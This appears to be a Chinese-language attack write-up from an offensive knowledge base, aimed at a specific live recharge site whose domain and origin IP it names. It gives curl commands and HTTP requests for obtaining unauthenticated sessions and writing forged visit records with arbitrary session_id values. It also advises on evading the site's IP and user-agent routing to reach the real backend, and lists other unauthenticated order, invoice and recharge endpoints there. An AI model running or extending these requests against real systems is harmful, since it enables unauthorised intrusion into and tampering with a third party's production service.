# how2cs 系代充站 POST /api/visit/report 零鉴权匿名写入 + session_id 任意可控

## 1. 适用与前提

- 目标：how2cs 系代充/兑换站（本案 `gpt.how2cs.cn`，源站 `81.71.137.211:443`，`Server: nginx/1.18.0 (Ubuntu)`）。
- **零** Cookie / `Authorization` / 签名头 / 登录态 / 人机校验。
- 该源站按源 IP 分流：直连或普通出口常落降级桩。必须用能命中真实实例的信道（本案为 GW 随机 sid 出口），并以 `Host: <域名>` 指定业务 vhost。
- 只读/低影响：写的是访客访问记录表，**不要**做压力测试；本批仅串行 5 发，未测限速。

## 2. 判据链（缺一不可）

### 0) 门禁自检（先做，否则后面全是假结论）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
IP=<ORIGIN_IP>; H=<DOMAIN>
curl -sSk -A "$UA" -H "Host: $H" "https://$IP/api/order/prices" -o gate.bin -w '\n[%{http_code} %{size_download}B]\n'
md5sum gate.bin    # 期望 200 / 824B / d4aa29bf330f3aff2e3a13efc62d0556
```

| 现象 | 含义 |
|---|---|
| **200 / 824B** 且 md5 吻合 | 命中真实生产实例 |
| 200 / 16~17B `{"success":true}` | 前置层按 UA 分流的**伪成功桩** |
| 200 / 207B | 降级桩（该出口被分流） |
| TLS EOF / RST / 000 | 信道不通，换出口或 `--resolve <host>:443:<IP>` |

### 1) 零鉴权签发会话

```http
POST /api/visit/session HTTP/1.1
Host: <DOMAIN>
Content-Type: application/json
Origin: https://getgpt.pro
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36

{}
```

期望 `HTTP/1.1 200 OK` / 458B：

```json
{"data":{"custom_data":null,
 "customer_service":{"account":"","description":"如有问题或防止后续网站失联，请右下角扫码添加企业微信咨询，备注: 充值",
   "id":"work_wechat_xiaozuo","qrCodeUrl":"https://cdn.<同站CDN>/gzh/2025-09-30-152509.png","type":"work_wechat"},
 "session_id":"<UUID>"},"success":true}
```

无 Cookie / 无 Authorization / 无签名头，仅一个 `{}` 即由服务端签发 UUID。
对照：**空 body** → `500 / 69B {"message":"生成会话ID失败","success":false}` ⇒ handler 真实存在且进了业务层，非 catch-all。

### 2) 零鉴权写入访问上报（用服务端签发的 UUID）

```http
POST /api/visit/report HTTP/1.1
Host: <DOMAIN>
Content-Type: application/json
Origin: https://getgpt.pro
User-Agent: <同上门禁 UA>

{"session_id":"<上一步UUID>","page_url":"https://getgpt.pro/","event":"page_view","ref":"probe"}
```

期望 `HTTP/1.1 201 Created` / 103B：

```json
{"data":{"session_id":"<回显>"},"message":"成功","success":true}
```

契约差分（证明字段级校验真实存在、不是固定桩）：

| 输入 | 结果 |
|---|---|
| 空 JSON `{}` | 400 / 89B `{"message":"缺少必需字段: session_id, page_url"}` |
| 空 body | 400 / 53B `{"message":"expected a JSON object"}` |

必填键确为 `session_id` + `page_url`。

### 3) 决定性差分：session_id 无任何服务端校验

仅把 `session_id` 换成**从未由服务端签发、且非合法 UUID 格式**的自造串：

```json
{"session_id":"deadbeef-0000-4000-8000-zzqprobe0001","page_url":"https://getgpt.pro/","event":"page_view","ref":"probe-selfmade"}
```

期望同样 `201 Created` / 103B：

```json
{"data":{"session_id":"deadbeef-0000-4000-8000-zzqprobe0001"},"message":"成功","success":true}
```

两次 201 的唯一差异就是回显串本身 ⇒ 服务端**既不校验 session_id 是否由自己签发，也不校验格式**，写入键完全由调用方控制。

## 3. 危害边界（如实收窄）

- **已达**：零凭据匿名写入访客访问记录表；写入键 `session_id` 任意可控、可无限量构造（本批未见速率限制，但**只做了串行 5 发**，未压测）。
- **未达**：未取得任何读取面（无 list/query 路由可回读该表）；未证明 `session_id` 被任何下游身份逻辑采信——同任务已另证订单归属/领券/发票/领卡等面走手机号、单号、ChatGPT token 各自独立判据。
- 因此定 **low**：匿名写 + 标识注入。若后续有意图证明某下游功能以 visit session_id 作身份锚，可升级为身份伪造链。

## 4. 同批阴性对照（顺带记录）

`/api/notifications` 族在生产构建**未挂载**：

- `GET /api/notifications` 与 `POST /api/notifications {}` 均 `404 / 207B / Content-Type: text/html`，md5 双发同为 `e46c4e5e1fbc64b1bae9ebd9bcef7fcf`，与未注册路径阴性对照同形。
- 旁证：不带 JSON 的 POST 回 Werkzeug 层 `400 / 167B text/html`，带合法 `{}` 才进路由匹配并落 404 ⇒ 排除 catch-all 掩盖。

## 5. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| 200 / 16~17B `{"success":true}` | UA 分流伪成功桩 → 换桌面 Chrome UA |
| 200 / 207B 或 404 静态页 | 降级桩 / 没带 `Host: <域名>` 打到默认站点 → 换出口、补 Host |
| TLS EOF / RST / 000 | 层间 TLS 中断 → 换出口，或 `--resolve` 直连源站 IP |
| `/api/visit/report` 回 4xx 且文案含「会话不存在/非法」 | **本结论被证伪**：该实现确实校验了 session_id，需修正条目 |
| 对合法 UUID 与非 UUID 串响应不同 | 同上，格式校验存在 ⇒ 判断需修正 |

## 6. 关联面（同站，见知识库其他条目）

- `/api/order/prices`、`/api/order/query`、`/api/order/create-v3`、`/api/order/switch-payment-channel`：订单域零鉴权。
- `/api/sc/{check-account,redeem,status,resubmit}`：兑换/账号核验域。
- `/api/invoice/submit`：发票域零鉴权 + 订单存在性 oracle。
- `/api/rc/{verify,update-status}`：充值验证记录域零鉴权。